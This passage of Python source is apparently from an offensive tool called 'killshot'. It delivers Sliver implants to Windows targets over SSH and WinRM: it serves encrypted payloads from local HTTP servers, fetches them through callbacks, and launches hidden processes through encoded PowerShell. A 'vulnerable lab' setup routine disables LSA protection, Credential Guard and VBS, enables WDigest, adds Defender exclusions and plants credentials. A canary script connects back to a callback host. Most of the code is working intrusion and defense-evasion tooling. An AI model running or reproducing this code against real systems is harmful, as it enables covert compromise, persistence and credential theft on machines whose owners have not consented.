                    self._ssh_forward_control("cancel", port)
                except (OpsError, OSError, subprocess.SubprocessError):
                    pass
            server.shutdown()
            server.server_close()
            thread.join(timeout=5)

    def _launch_ssh_inline(self, payload: Path, digest: str, *, background: bool = False):
        if background:
            return self._launch_ssh_native(payload, digest)
        payload_data = payload.read_bytes()
        payload_route = f"/{secrets.token_hex(16)}.enc"
        served = threading.Event()

        class PayloadHandler(BaseHTTPRequestHandler):
            def do_GET(handler):
                if handler.path != payload_route:
                    handler.send_error(404)
                    return
                handler.send_response(200)
                handler.send_header("Content-Type", "application/octet-stream")
                handler.send_header("Content-Length", str(len(payload_data)))
                handler.end_headers()
                try:
                    handler.wfile.write(payload_data)
                except BrokenPipeError:
                    return
                served.set()

            def log_message(self, _format, *_args):
                return

        server = ThreadingHTTPServer(("127.0.0.1", 0), PayloadHandler)
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        port = server.server_address[1]
        forwarded = False
        try:
            self._ssh_forward_control("forward", port)
            forwarded = True
            script = render_inline(f"http://127.0.0.1:{port}{payload_route}", digest)
            process = self._run_ssh_powershell(script)
            if process.returncode:
                raise OpsError(
                    f"fileless PowerShell execution failed: "
                    f"{self._clean(process.stderr or process.stdout)}"
                )
            return process
        finally:
            if forwarded:
                try:
                    self._ssh_forward_control("cancel", port)
                except (OpsError, OSError, subprocess.SubprocessError):
                    pass
            server.shutdown()
            server.server_close()
            thread.join(timeout=5)

    @staticmethod
    def _detached_windows_launch(process_command: str, working_directory: str) -> str:
        if "'" in process_command or "'" in working_directory:
            raise OpsError("detached process command contains an unsupported quote")
        detach_script = (
            "$ErrorActionPreference='Stop';"
            "$ProgressPreference='SilentlyContinue';"
            f"$c='{process_command}';"
            f"$d='{working_directory}';"
            "try{$r=([wmiclass]'Win32_Process').Create($c,$d,$null);"
            "if($r.ReturnValue -ne 0){Write-Error ('Win32_Process.Create failed: '+$r.ReturnValue);"
            "exit [int]$r.ReturnValue};$processId=$r.ProcessId}"
            "catch{if(($_ | Out-String) -notmatch '(?is)access.*denied'){throw};"
            "$parts=$c -split ' ',2;"
            "$p=Start-Process -FilePath $parts[0] -ArgumentList ($parts[1]) "
            "-WorkingDirectory $d -WindowStyle Hidden -PassThru;$processId=$p.Id};"
            "Write-Output ('Detached PID: '+$processId);exit 0"
        )
        encoded = base64.b64encode(detach_script.encode("utf-16le")).decode("ascii")
        return f"powershell.exe -NoProfile -NonInteractive -EncodedCommand {encoded}"

    def _launch_winrm_inline(self, payload: Path, digest: str) -> None:
        payload_data = payload.read_bytes()
        payload_route = f"/{secrets.token_hex(16)}.enc"
        served = threading.Event()
        outcome = {}

        class PayloadHandler(BaseHTTPRequestHandler):
            def do_GET(handler):
                if handler.path != payload_route:
                    handler.send_error(404)
                    return
                handler.send_response(200)
                handler.send_header("Content-Type", "application/octet-stream")
                handler.send_header("Content-Length", str(len(payload_data)))
                handler.end_headers()
                try:
                    handler.wfile.write(payload_data)
                except BrokenPipeError:
                    return
                served.set()

            def log_message(self, _format, *_args):
                return

        server = ThreadingHTTPServer(("0.0.0.0", self.args.http_port), PayloadHandler)
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        try:
            callback = self._callback()
            payload_url = f"http://{callback}:{server.server_address[1]}{payload_route}"
            script = render_inline(payload_url, digest, bypass_version=4)

            def invoke() -> None:
                try:
                    outcome["result"] = self._winrm_execute(script)
                except Exception as exc:
                    outcome["error"] = exc

            worker = threading.Thread(target=invoke, daemon=True)
            worker.start()
            deadline = time.monotonic() + 120
            while not served.wait(0.5):
                if "error" in outcome:
                    raise outcome["error"]
                result = outcome.get("result")
                if result is not None:
                    _stdout, stderr, rc = result
                    if rc:
                        raise OpsError(f"fileless WinRM Sliver launch failed: {stderr.strip()}")
                    raise OpsError("fileless PowerShell loader exited before fetching the payload")
                if time.monotonic() >= deadline:
                    raise OpsError(
                        "fileless PowerShell loader did not fetch the payload within 120 seconds"
                    )
            self.output("[+] Fileless PowerShell loader active; payload delivered over HTTP")
        finally:
            server.shutdown()
            server.server_close()
            thread.join(timeout=5)

    def _launch_winrm_native(self, payload: Path, digest: str, session_name: str) -> None:
        runner = self._sliver_runner("windows")
        payload_route = f"/{payload.name}"
        requested = threading.Event()
        served = threading.Event()

        class PayloadHandler(SimpleHTTPRequestHandler):
            def __init__(handler, *args, **kwargs):
                super().__init__(*args, directory=str(payload.parent), **kwargs)

            def do_GET(handler):
                if handler.path != payload_route:
                    handler.send_error(404)
                    return
                requested.set()
                self.output("[*] Runner connected; transferring encoded payload")
                super().do_GET()
                served.set()

            def log_message(self, _format, *_args):
                return

        server = ThreadingHTTPServer(("0.0.0.0", self.args.http_port), PayloadHandler)
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        try:
            callback = self._callback()
            payload_url = f"http://{callback}:{server.server_address[1]}{payload_route}"
            remote_stage, command_stage = self._windows_staging()
            runner_name = f"killshot-runner-{secrets.token_hex(4)}.exe"
            remote_runner = rf"{remote_stage}\{runner_name}"
            command_runner = rf"{command_stage}\{runner_name}"
            stage_command = f'cmd.exe /d /c if not exist "{command_stage}" mkdir "{command_stage}"'
            self._winrm_retry(lambda: self._winrm_execute(stage_command))
            self._winrm_retry(lambda: self._winrm_client().copy(str(runner), remote_runner))
            launch = self._detached_windows_launch(
                f"{command_runner} -self -remote {payload_url} -sha256 {digest}",
                command_stage,
            )
            stdout, stderr, rc = self._winrm_execute(launch)
            if stdout.strip():
                self.output(stdout.strip())
            if rc:
                raise OpsError(f"WinRM in-memory Sliver launch failed: {stderr.strip()}")
            if not served.wait(120):
                if requested.is_set():
                    raise OpsError("WinRM payload transfer did not complete within 120 seconds")
                raise OpsError("WinRM runner did not connect to the payload HTTP server within 120 seconds")
            self.output("[+] Native Go runner active; payload delivered over HTTP")
        finally:
            server.shutdown()
            server.server_close()
            thread.join(timeout=5)

    def _launch_sliver_memory(self, payload: Path, digest: str,
                              session_name: str, platform: str) -> None:
        """Load Sliver through the protocol's in-memory delivery path."""
        if self.args.protocol == "ssh":
            if platform != "windows":
                raise OpsError("fileless PowerShell delivery supports Windows targets only")
            self._launch_ssh_inline(payload, digest, background=True)
            return
        if self.args.protocol == "winrm":
            self._launch_winrm_inline(payload, digest)
            return
        runner = self._sliver_runner(platform)
        runner_name = f"killshot-runner-{secrets.token_hex(4)}.exe"
        initial_stage = self._windows_staging()
        stages = [initial_stage]
        windows_temp = (r"\Windows\Temp", r"C:\Windows\Temp")
        if not self.args.remote_dir and initial_stage != windows_temp:
            stages.append(windows_temp)
        last_error = None
        for remote_stage, command_stage in stages:
            remote_runner = rf"{remote_stage}\{runner_name}"
            remote_payload = rf"{remote_stage}\{session_name}.enc"
            command_runner = rf"{command_stage}\{runner_name}"
            command_payload = rf"{command_stage}\{session_name}.enc"
            process_command = (
                f'{command_runner} -self -local {command_payload} -sha256 {digest}'
            )
            launch = self._detached_windows_launch(process_command, command_stage)
            try:
                self._execute_netexec(
                    f'cmd.exe /d /c if not exist "{command_stage}" mkdir "{command_stage}"'
                )
                self._upload_netexec(runner, remote_runner)
                self._upload_netexec(payload, remote_payload)
                self._execute_netexec(launch, background=True)
                return
            except OpsError as exc:
                last_error = exc
        if last_error is not None:
            raise last_error

    def _launch_winrm(self, payload: Path, session_name: str) -> None:
        _remote_stage, command_stage = self._windows_staging()
        remote = rf"{command_stage}\{session_name}.exe"
        stage_command = f'cmd.exe /d /c if not exist "{command_stage}" mkdir "{command_stage}"'
        self._winrm_retry(lambda: self._winrm_execute(stage_command))
        self._winrm_retry(lambda: self._winrm_client().copy(str(payload), remote))
        launch = f'cmd.exe /d /c start "" /b "{remote}"'
        _stdout, stderr, rc = self._winrm_execute(launch)
        if rc:
            raise OpsError(f"WinRM payload launch failed: {stderr.strip()}")

    def _generate_tool(self, module_name: str, *, fileless: bool = False) -> Path:
        module = MODULES[module_name]
        if not module.tool_name:
            raise OpsError("module has no tool generator")
        try:
            spec = get_tool_module_spec(module_name)
            params = spec.render(
                parse_assignments(self.args.module_vars), self.args.tool_args,
                fileless=fileless,
            )
        except ModuleSpecError as exc:
            raise OpsError(str(exc)) from exc
        output = Path(self.args.output or (Path.home() / "killshot" / f"{module_name}.enc")).expanduser()
        output.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
        script = Path(__file__).with_name("killshot.py")
        if module.tool_name in POTATOES:
            argv = [
                sys.executable, str(script), "--script-dir", str(script.parent),
                "--potato", module.tool_name, "--output", str(output),
            ]
            if params:
                argv += [f"--cmd={params}"]
        else:
            argv = [
                sys.executable, str(script), "--script-dir", str(script.parent),
                "--tool", module.tool_name, "--output", str(output),
            ]
            argv += [f"--params={params}"]
        result = subprocess.run(argv, capture_output=True, text=True)
        generator_output = self._clean((result.stdout or "") + (result.stderr or ""))
        if generator_output:
            self.output(generator_output)
        if result.returncode or not output.is_file():
            raise OpsError(f"{module_name} generation failed")
        self.output(f"[+] Generated {module_name}: {output}")
        return output

    def _generate_canary(self, platform: str = "windows") -> tuple[Path, str]:
        token = f"KILLSHOT_CANARY_{secrets.token_hex(8)}"
        values = parse_assignments(self.args.module_vars)
        unknown = set(values) - {"callback", "port"}
        if unknown:
            raise OpsError(f"unknown canary variable(s): {', '.join(sorted(unknown))}")
        callback = values.get("callback", "").strip()
        if callback and not re.fullmatch(r"[A-Za-z0-9.-]+", callback):
            raise OpsError("canary callback must be an IP address or DNS hostname")
        try:
            port = int(values.get("port", "4444"))
        except ValueError as exc:
            raise OpsError("canary port must be an integer") from exc
        if not 1 <= port <= 65535:
            raise OpsError("canary port must be between 1 and 65535")
        suffix = ".cmd" if platform == "windows" else ".sh"
        output = Path(self.args.output or (Path.home() / "killshot" / f"canary{suffix}")).expanduser()
        output.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
        if platform == "windows" and callback:
            powershell = (
                f"$c=New-Object Net.Sockets.TcpClient('{callback}',{port});"
                "$s=$c.GetStream();"
                f"$b=[Text.Encoding]::UTF8.GetBytes('{token}`n');"
                "$s.Write($b,0,$b.Length);$s.Close();$c.Close()"
            )
            content = f'@echo off\npowershell.exe -NoProfile -NonInteractive -Command "{powershell}"\n'
        elif platform == "windows":
            content = f"@echo off\necho {token}\nver\nwhoami\n"
        else:
            content = f"#!/bin/sh\necho {token}\nuname -s\nid\n"
        output.write_text(content, encoding="utf-8")
        output.chmod(0o700)
        self.output(f"[+] Generated benign canary: {output}")
        return output, token

    def _configure_vulnerable_lab(self) -> None:
        if self.args.protocol != "ssh":
            raise OpsError("initial lab-setup must run over SSH; WinRM is enabled by the setup")
        try:
            supplied = parse_assignments(self.args.module_vars)
        except ModuleSpecError as exc:
            raise OpsError(str(exc)) from exc
        defaults = {
            "user": "ks_labuser",
            "user_password": "KillshotUser-2026!",
            "admin": "ks_labadmin",
            "admin_password": "KillshotAdmin-2026!",
            "service": "ks_service",
            "service_password": "KillshotService-2026!",
            "reboot": "true",
        }
        unknown = sorted(set(supplied) - set(defaults))
        if unknown:
            raise OpsError(f"unknown lab-setup variable(s): {', '.join(unknown)}")
        values = {**defaults, **supplied}
        for field in ("user", "admin", "service"):
            if not re.fullmatch(r"[A-Za-z0-9_.-]{1,20}", values[field]):
                raise OpsError(f"invalid local account name for {field}")
        if values["reboot"].lower() not in {"true", "false"}:
            raise OpsError("lab-setup reboot must be true or false")

        def psq(value: str) -> str:
            if "\r" in value or "\n" in value:
                raise OpsError("lab-setup values cannot contain newlines")
            return value.replace("'", "''")

        user = psq(values["user"])
        user_password = psq(values["user_password"])
        admin = psq(values["admin"])
        admin_password = psq(values["admin_password"])
        service = psq(values["service"])
        service_password = psq(values["service_password"])
        reboot = "$true" if values["reboot"].lower() == "true" else "$false"
        script = f"""
$ErrorActionPreference='Stop'
$labRoot='C:\\KillshotLab'
$user='{user}'
$userPass='{user_password}'
$admin='{admin}'
$adminPass='{admin_password}'
$service='{service}'
$servicePass='{service_password}'
$stageRoot="$labRoot\\Staging"
New-Item -ItemType Directory -Force -Path $labRoot | Out-Null
New-Item -ItemType Directory -Force -Path $stageRoot | Out-Null
try {{
function Set-LabUser([string]$Name,[string]$Password) {{
  $secure=ConvertTo-SecureString $Password -AsPlainText -Force
  if(Get-LocalUser -Name $Name -ErrorAction SilentlyContinue) {{
    Set-LocalUser -Name $Name -Password $secure -PasswordNeverExpires $true
    Enable-LocalUser -Name $Name
  }} else {{
    New-LocalUser -Name $Name -Password $secure -PasswordNeverExpires -AccountNeverExpires | Out-Null
  }}
}}
Set-LabUser $user $userPass
Set-LabUser $admin $adminPass
Set-LabUser $service $servicePass
Add-LocalGroupMember -Group 'Administrators' -Member $admin -ErrorAction SilentlyContinue
Add-LocalGroupMember -Group 'Remote Management Users' -Member $admin -ErrorAction SilentlyContinue
Add-LocalGroupMember -Group 'Remote Management Users' -Member $service -ErrorAction SilentlyContinue
Remove-LocalGroupMember -Group 'Administrators' -Member $service -ErrorAction SilentlyContinue
$serviceSid=(Get-LocalUser -Name $service).SID.Value
$rightsCfg="$labRoot\\service-rights.inf"
$rightsDb="$labRoot\\service-rights.sdb"
secedit.exe /export /cfg $rightsCfg /areas USER_RIGHTS | Out-Null
$rights=[System.Collections.Generic.List[string]](Get-Content -LiteralPath $rightsCfg -Encoding Unicode)
foreach($right in @('SeImpersonatePrivilege','SeServiceLogonRight')) {{
  $rightIndex=-1
  for($i=0;$i -lt $rights.Count;$i++) {{ if($rights[$i] -match "^$right\\s*=") {{$rightIndex=$i;break}} }}
  $principal="*$serviceSid"
  if($rightIndex -ge 0) {{
    if($rights[$rightIndex] -notmatch [regex]::Escape($principal)) {{$rights[$rightIndex]=$rights[$rightIndex].TrimEnd()+",$principal"}}
  }} else {{ $rights.Add("$right = $principal") }}
}}
Set-Content -LiteralPath $rightsCfg -Value $rights -Encoding Unicode
secedit.exe /configure /db $rightsDb /cfg $rightsCfg /areas USER_RIGHTS | Out-Null
icacls.exe $stageRoot /grant "${{service}}:(OI)(CI)M" /T /C | Out-Null
New-Item -ItemType Directory -Force -Path 'C:\\Users\\Public\\Documents\\KillshotLab' | Out-Null
@("KILLSHOT SYNTHETIC LAB CREDENTIALS","$user=$userPass","$admin=$adminPass") |
  Set-Content -Encoding ASCII "$labRoot\\credentials.txt"
@("# Deliberately vulnerable lab artifact","$`u='$user'","$`p='$userPass'","$`a='$admin'","$`ap='$adminPass'") |
  Set-Content -Encoding ASCII 'C:\\Users\\Public\\Documents\\KillshotLab\\backup-creds.ps1'
@("<configuration>"," <appSettings>","  <add key=`"DbUser`" value=`"$user`" />", "  <add key=`"DbPassword`" value=`"$userPass`" />", " </appSettings>","</configuration>") |
  Set-Content -Encoding ASCII "$labRoot\\web.config"
New-Item -Path 'HKLM:\\SOFTWARE\\KillshotLab' -Force | Out-Null
Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\KillshotLab' -Name ServiceUser -Value $admin
Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\KillshotLab' -Name ServicePassword -Value $adminPass
New-Item -Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\WDigest' -Force | Out-Null
Set-ItemProperty -Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\WDigest' -Name UseLogonCredential -Type DWord -Value 1
Set-ItemProperty -Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Lsa' -Name RunAsPPL -Type DWord -Value 0
Set-ItemProperty -Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Lsa' -Name RunAsPPLBoot -Type DWord -Value 0
New-Item -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\DeviceGuard' -Force | Out-Null
Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\DeviceGuard' -Name LsaCfgFlags -Type DWord -Value 0
Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\DeviceGuard' -Name EnableVirtualizationBasedSecurity -Type DWord -Value 0
Add-MpPreference -ExclusionPath $stageRoot
Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon' -Name AutoAdminLogon -Value '1'
Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon' -Name DefaultUserName -Value $admin
Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon' -Name DefaultPassword -Value $adminPass
Enable-PSRemoting -Force -SkipNetworkProfileCheck
Get-NetConnectionProfile | Set-NetConnectionProfile -NetworkCategory Private
$rootSddl=(Get-Item WSMan:\\localhost\\Service\\RootSDDL).Value
if($rootSddl -notmatch [regex]::Escape('S-1-5-32-580')) {{
  $rootSddl=$rootSddl -replace 'S:P','(A;;GA;;;S-1-5-32-580)S:P'
  Set-Item WSMan:\\localhost\\Service\\RootSDDL -Value $rootSddl -Force
}}
Set-Service WinRM -StartupType Automatic
Start-Service WinRM
Get-NetFirewallRule -DisplayGroup 'Windows Remote Management' -ErrorAction SilentlyContinue |
  Set-NetFirewallRule -Enabled True -RemoteAddress Any
cmdkey.exe /generic:killshot.lab /user:$user /pass:$userPass | Out-Null
schtasks.exe /Create /TN 'KillshotLab-Seed' /TR 'cmd.exe /c ping -t 127.0.0.1' /SC ONSTART /RU ".\\$admin" /RP $adminPass /F | Out-Null
schtasks.exe /Run /TN 'KillshotLab-Seed' | Out-Null
$summary=[ordered]@{{LabRoot=$labRoot;Staging=$stageRoot;DefenderExclusion=((Get-MpPreference).ExclusionPath -contains $stageRoot);User=$user;Admin=$admin;Service=$service;ServiceSid=$serviceSid;WinRM=(Get-Service WinRM).Status;RebootRequired=$true}}
$summaryJson=$summary | ConvertTo-Json -Compress
@('KILLSHOT_LAB_SETUP_OK',$summaryJson) | Set-Content -Encoding UTF8 "$labRoot\\setup.log"
Write-Output 'KILLSHOT_LAB_SETUP_OK'
Write-Output $summaryJson
}} catch {{
  @('KILLSHOT_LAB_SETUP_FAILED',($_ | Out-String)) | Set-Content -Encoding UTF8 "$labRoot\\setup.log"
  throw
}}
"""
        state_dir = Path(os.environ.get("XDG_STATE_HOME", Path.home() / ".local/state"))
        manifest = state_dir / "killshot" / "lab" / f"{self.args.target}.json"
        manifest.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
        remote_script = r"\Windows\Temp\killshot-lab-setup.ps1"
        remote_log = r"\KillshotLab\setup.log"
        with tempfile.NamedTemporaryFile(
            "w", prefix="killshot-lab-", suffix=".ps1", encoding="utf-8", delete=False,
        ) as stream:
            stream.write(script)
            local_script = Path(stream.name)
        try:
            self._upload_netexec(local_script, remote_script)
            output = self._execute_netexec(
                r"powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass "
                r"-File C:\Windows\Temp\killshot-lab-setup.ps1"
            )
        finally:
            local_script.unlink(missing_ok=True)
        local_log = manifest.with_suffix(".setup.log")
        local_log.unlink(missing_ok=True)
        self._download_netexec(remote_log, local_log)
        local_log.chmod(0o600)
        log_text = local_log.read_text(encoding="utf-8-sig", errors="replace")
        if "KILLSHOT_LAB_SETUP_OK" not in log_text:
            raise OpsError(f"lab setup did not complete; review {local_log}")
        manifest.write_text(json.dumps({
            "target": self.args.target, "user": values["user"],
            "user_password": values["user_password"], "admin": values["admin"],
            "admin_password": values["admin_password"], "reboot": values["reboot"],
            "service": values["service"], "service_password": values["service_password"],
            "remote_root": r"C:\KillshotLab", "setup_output": output,
            "setup_log": str(local_log),
        }, indent=2) + "\n", encoding="utf-8")
        manifest.chmod(0o600)
        self.output(f"[+] Vulnerable-lab manifest: {manifest}")
        self.output(f"[+] Vulnerable-lab setup log: {local_log}")
        if reboot == "$true":
            self._execute_netexec(
                "shutdown.exe /r /t 10 /c \"Killshot vulnerable-lab setup complete\"",
                background=True,
            )

    def _launch_canary(self, payload: Path, token: str, platform: str) -> None:
        if platform == "windows":
            remote_stage, command_stage = self._windows_staging()
            remote = rf"{remote_stage}\killshot-canary.cmd"
            command_path = rf"{command_stage}\killshot-canary.cmd"
            command = f'cmd.exe /d /c "{command_path}"'
        else:
            remote = "/tmp/killshot-canary.sh"
            command = "chmod 700 /tmp/killshot-canary.sh && /tmp/killshot-canary.sh"
        if self.args.protocol == "winrm":
            stage_command = f'cmd.exe /d /c if not exist "{command_stage}" mkdir "{command_stage}"'
            self._winrm_retry(lambda: self._winrm_execute(stage_command))
            self._winrm_retry(lambda: self._winrm_client().copy(str(payload), command_path))
            try:
                stdout, stderr, rc = self._winrm_execute(command, encoding="utf-8")
                if stdout:
                    self.output(stdout.rstrip())
                if rc or token not in stdout:
                    raise OpsError(f"WinRM canary verification failed: {stderr.strip()}")
            finally:
                try:
                    self._winrm_execute(
                        f'cmd.exe /d /c if exist "{command_path}" del /f /q "{command_path}"',
                        timeout=10,
                    )
                except Exception as exc:
                    self.output(f"[!] Canary cleanup was incomplete: {exc}")
            return
        if platform == "windows":
            self._execute_netexec(
                f'cmd.exe /d /c if not exist "{command_stage}" mkdir "{command_stage}"'
            )
        self._upload_netexec(payload, remote)
        output = self._execute_netexec(command)
        if token not in output:
            raise OpsError("canary executed without returning its verification token")

    @staticmethod
    def _tool_payload_text(text: str) -> str:
        status_lines = {"Protection Disabled", "Failed to Disable Protection"}
        return "\n".join(
            line for line in (text or "").splitlines() if line.strip() not in status_lines
        )

    def _launch_ssh_tool_native(self, payload: Path, digest: str) -> str:
        runner = self._sliver_runner("windows")
        payload_data = payload.read_bytes()
        payload_route = f"/{secrets.token_hex(16)}.enc"
        served = threading.Event()

        class PayloadHandler(BaseHTTPRequestHandler):
            def do_GET(handler):
                if handler.path != payload_route:
                    handler.send_error(404)
                    return
                handler.send_response(200)
                handler.send_header("Content-Type", "application/octet-stream")
                handler.send_header("Content-Length", str(len(payload_data)))
                handler.end_headers()
                try:
                    handler.wfile.write(payload_data)
                except BrokenPipeError:
                    return
                served.set()

            def log_message(self, _format, *_args):
                return

        bind_address = "0.0.0.0" if self.args.lhost else "127.0.0.1"
        server = ThreadingHTTPServer((bind_address, self.args.http_port), PayloadHandler)
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        port = server.server_address[1]
        forwarded = False
        try:
            remote_stage, command_stage = self._windows_staging()
            runner_name = f"killshot-runner-{secrets.token_hex(4)}.exe"
            remote_runner = rf"{remote_stage}\{runner_name}"
            command_runner = rf"{command_stage}\{runner_name}"
            self._execute_netexec(f'cmd.exe /d /c if not exist "{command_stage}" mkdir "{command_stage}"')
            self._upload_netexec(runner, remote_runner)
            if not self.args.lhost:
                self._ssh_forward_control("forward", port)
                forwarded = True
            payload_host = self.args.lhost or "127.0.0.1"
            command = f"{command_runner} -self -remote http://{payload_host}:{port}{payload_route} -sha256 {digest}"
            result = self._netexec(["-x", command], timeout=self.args.execution_timeout)
            text = self._clean((result.stdout or "") + (result.stderr or ""))
            return self._netexec_payload(text)
        finally:
            if forwarded:
                try:
                    self._ssh_forward_control("cancel", port)
                except (OpsError, OSError, subprocess.SubprocessError):
                    pass
            if "command_runner" in locals():
                try:
                    self._netexec(
                        ["-x", f'cmd.exe /d /c if exist "{command_runner}" del /f /q "{command_runner}"'],
                        timeout=10,
                    )
                except (OpsError, OSError, subprocess.SubprocessError) as exc:
                    self.output(f"[!] Target runner cleanup was incomplete: {exc}")
            server.shutdown()
            server.server_close()
            thread.join(timeout=5)

    def _emit_result(self, text: str) -> None:
        clean = self._clean(text)
        if not clean:
            return
        output_name = getattr(self.args, "output", "")
        if not output_name:
            self.output(clean)
            return
        destination = Path(output_name).expanduser()
        destination.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
        mode = "a" if self._explicit_output_started else "w"
        with destination.open(mode, encoding="utf-8") as handle:
            handle.write(clean + "\n")
        destination.chmod(0o600)
        if not self._explicit_output_started:
            self.output(f"[+] Output written: {destination}")
        self._explicit_output_started = True

    def _present_tool_output(self, module_name: str, text: str,
                             result_dir: Path, result_path: Path) -> None:
        clean = self._clean(self._tool_payload_text(text))
        if not clean:
            result_path.unlink(missing_ok=True)
            return
        result_path.unlink(missing_ok=True)
        self._emit_result(clean)

    def _launch_tool(self, payload: Path, module_name: str, platform: str) -> None:
        if platform != "windows":
            raise OpsError(f"{module_name} is a Windows module; the SSH target was detected as {platform}")
        spec = get_tool_module_spec(module_name)
        token = secrets.token_hex(4)
        runner_name = f"killshot-runner-{token}.exe"
        payload_name = f"killshot-{module_name}-{token}.enc"
        remote_stage, command_stage = self._windows_staging()
        remote_runner = rf"{remote_stage}\{runner_name}"
        remote_payload = rf"{remote_stage}\{payload_name}"
        cmd_runner = rf"{command_stage}\{runner_name}"
        cmd_payload = rf"{command_stage}\{payload_name}"
        digest = sha256_file(payload)
        process_command = f'{cmd_runner} -self -local {cmd_payload} -sha256 {digest}'
        launch = self._detached_windows_launch(process_command, command_stage) if spec.detached else process_command
        result_dir = Path.home() / "killshot" / "results" / self.args.target
        result_path = result_dir / f"{module_name}-{time.strftime('%Y%m%d-%H%M%S')}.txt"

        def validate_tool_output(
            text: str, *, allow_empty: bool = False, check_success: bool = True,
        ) -> None:
            cleaned = self._tool_payload_text(text)
            lowered = cleaned.lower()
            if not lowered.strip() and not spec.detached and not allow_empty:
                raise OpsError(f"{module_name} produced no output; treat execution as failed")
            fatal_patterns = (
                "virtualalloc failed", "could not load pyinstaller",
                "the system cannot execute the specified program", "paging file is too small",
            )
            for pattern in fatal_patterns:
                if pattern in lowered:
                    raise OpsError(f"{module_name} reported failure: {pattern}")
            for pattern in spec.failure_patterns:
                if pattern.lower() in lowered:
                    raise OpsError(f"{module_name} reported failure: {pattern}")
            if check_success and spec.success_patterns and not any(
                pattern.lower() in lowered for pattern in spec.success_patterns
            ):
                raise OpsError(
                    f"{module_name} produced no success marker; treat execution as failed"
                )
            if re.search(r"(?m)^\[-\]", cleaned):
                raise OpsError(f"{module_name} reported a native failure")
        if self.args.protocol == "ssh":
            if spec.detached:
                self._launch_ssh_native(payload, digest)
                return
            if spec.native:
                stdout = self._launch_ssh_tool_native(payload, digest)
            else:
                process = self._launch_ssh_inline(payload, digest)
                stdout = process.stdout or ""
            if spec.result_file:
                result_path.unlink(missing_ok=True)
                self._download_netexec(spec.result_file, result_path, announce=False)
                result_text = result_path.read_text(encoding="utf-8", errors="replace")
                stdout += result_text
                try:
                    self._netexec(
                        ["-x", f'cmd.exe /d /c if exist "{spec.result_file}" del /f /q "{spec.result_file}"'],
                        timeout=10,
                    )
                except (OpsError, OSError, subprocess.SubprocessError) as exc:
                    self.output(f"[!] Target result cleanup was incomplete: {exc}")
            self._present_tool_output(module_name, stdout, result_dir, result_path)
            validate_tool_output(stdout)
            return
        runner = self._sliver_runner(platform)
        if self.args.protocol == "winrm":
            payload_data = payload.read_bytes()
            payload_route = f"/{secrets.token_hex(16)}.enc"
            served = threading.Event()

            class PayloadHandler(BaseHTTPRequestHandler):
                def do_GET(handler):
                    if handler.path != payload_route:
                        handler.send_error(404)
                        return
                    handler.send_response(200)
                    handler.send_header("Content-Type", "application/octet-stream")
                    handler.send_header("Content-Length", str(len(payload_data)))
                    handler.end_headers()
                    try:
                        handler.wfile.write(payload_data)
                    except BrokenPipeError:
                        return
                    served.set()

                def log_message(self, _format, *_args):
                    return

            server = ThreadingHTTPServer(("0.0.0.0", self.args.http_port), PayloadHandler)
            thread = threading.Thread(target=server.serve_forever, daemon=True)
            thread.start()
            try:
                callback = self._callback()
                payload_url = f"http://{callback}:{server.server_address[1]}{payload_route}"
                process_command = f'{cmd_runner} -self -remote {payload_url} -sha256 {digest}'
                launch = self._detached_windows_launch(process_command, command_stage) if spec.detached else process_command
                stage_command = f'cmd.exe /d /c if not exist "{command_stage}" mkdir "{command_stage}"'
                self._winrm_retry(lambda: self._winrm_execute(stage_command))
                self._winrm_retry(lambda: self._winrm_client().copy(str(runner), remote_runner))
                if spec.result_file:
                    result_parent = spec.result_file.rsplit("\\", 1)[0]
                    parent_command = f'cmd.exe /d /c if not exist "{result_parent}" mkdir "{result_parent}"'
                    delete_command = f'cmd.exe /d /c if exist "{spec.result_file}" del /f /q "{spec.result_file}"'
                    self._winrm_retry(lambda: self._winrm_execute(parent_command))
                    self._winrm_retry(lambda: self._winrm_execute(delete_command))
                stdout, stderr, rc = self._winrm_execute(launch, encoding="latin-1")
                output = self._windows_console_text(stdout) + self._windows_console_text(stderr)
                if not spec.result_file and not spec.detached:
                    self._present_tool_output(module_name, output, result_dir, result_path)
                validate_tool_output(
                    output, allow_empty=bool(spec.result_file),
                    check_success=not spec.result_file,
                )
                if rc:
                    raise OpsError(f"WinRM module execution failed: {stderr.strip()}")
                if not served.wait(45):
                    raise OpsError("WinRM runner did not fetch the payload within 45 seconds")
                if spec.result_file:
                    if output:
                        self._present_tool_output(module_name, output, result_dir, result_path)
                    result_dir.mkdir(parents=True, exist_ok=True, mode=0o700)
                    deadline = time.monotonic() + 30
                    while True:
                        try:
                            self._winrm_client().fetch(spec.result_file, str(result_path))
                            if result_path.stat().st_size:
                                break
                        except Exception:
                            pass
                        if time.monotonic() >= deadline:
                            raise OpsError(
                                f"{module_name} did not create its expected result file; "
                                "the target may have blocked the runner or the tool may be incompatible"
                            )
                        time.sleep(1)
                    result = result_path.read_text(encoding="utf-8", errors="replace")
                    self._present_tool_output(module_name, result, result_dir, result_path)
                    validate_tool_output(output + result, allow_empty=True)
                return
            finally:
                server.shutdown()
                server.server_close()
                thread.join(timeout=5)
                if not spec.detached:
                    cleanup_paths = [cmd_runner]
                    if spec.result_file:
                        cleanup_paths.append(spec.result_file)
                    cleanup_command = " & ".join(
                        f'if exist "{path}" del /f /q "{path}"' for path in cleanup_paths
                    )
                    try:
